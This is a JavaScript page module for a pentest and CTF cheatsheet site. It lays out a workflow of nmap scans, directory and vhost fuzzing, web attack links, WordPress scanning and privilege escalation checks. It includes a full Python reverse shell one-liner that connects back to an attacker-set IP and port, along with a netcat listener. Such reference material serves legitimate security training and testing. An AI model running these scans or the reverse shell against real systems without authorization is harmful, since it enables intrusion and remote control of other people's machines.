import { h2, h3, h4, p, cmd, note } from '../lib.mjs';

export default {
  slug: 'overview',
  title: 'Overview',
  eyebrow: 'cat overview.md',
  lead: 'A practical pentest / CTF workflow — enumerate, find a foothold, escalate. Set your target values in the bar above and every command updates automatically.',
  description: "Yunolay's web cheatsheet: enumeration, web attacks, shells and privilege escalation at a glance.",
  body: [
    note('Set `target_ip`, `target_domain` etc. once in the **vars** bar. Values are saved in your browser and shared across every page.'),

    h2('Basic Enumeration'),
    p('Full walkthrough: [Basic Enumeration](basic_enumeration).'),
    h3('Port scan'),
    h4('Linux'),
    cmd('nmap -sV -sC -p- --min-rate 5000 $target_ip -oN nmap/$target_ip.log'),
    h4('Windows / filtered host'),
    cmd('nmap -sV -sC -p- -Pn --min-rate 5000 $target_ip -oN nmap/$target_ip.log'),
    cmd('nmap -n -vv -A --min-parallelism=50 --max-parallelism=150 --min-rate 5000 -Pn $target_ip', { note: 'tcpwrapped bypass' }),

    h3('Web — directory & vhost'),
    cmd('gobuster dir -u http://$target_ip/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt -t 50'),
    cmd('ffuf -u http://$target_ip/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories-lowercase.txt -t 50'),
    cmd('ffuf -u http://$target_domain/ -H "Host: FUZZ.$target_domain" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 50', { note: 'vhost fuzz' }),

    h2('Web Attacks'),
    p('Per-class notes and payloads: [Web Attacks overview](web_attack/web_attack).'),
    p('[SQL Injection](web_attack/sql_injection) · [XSS](web_attack/cross_site_scripting) · [OS Command Injection](web_attack/os_command_injection) · [LFI](web_attack/local_file_inclusion) · [RFI](web_attack/remote_file_inclusion) · [SSTI](web_attack/server_side_template_injection) · [XXE](web_attack/xml_external_entity)'),

    h2('Shells'),
    p('Reverse shells, web shells, TTY upgrades: [Shells](shell).'),
    h4('Reverse shell (python3)'),
    cmd('python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("$local_ip",$local_port));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")\''),
    h4('Listener'),
    cmd('nc -lvnp $local_port'),
    h4('TTY upgrade'),
    cmd('python3 -c \'import pty; pty.spawn("/bin/bash")\''),

    h2('CMS'),
    p('CMS-specific enumeration: [CMS overview](cms/cms) · [WordPress](cms/wordpress) · [Joomla](cms/joomla) · [Grafana](cms/grafana).'),
    h4('WordPress quick scan'),
    cmd('wpscan --url http://$target_domain --enumerate u,p,vp'),

    h2('Privilege Escalation'),
    p('[Linux](linux/linux_local_privilege_escalation) · [Windows](windows/windows_local_privilege_escalation).'),
    h4('Linux first look'),
    cmd('id; sudo -l; uname -a'),
  ],
};
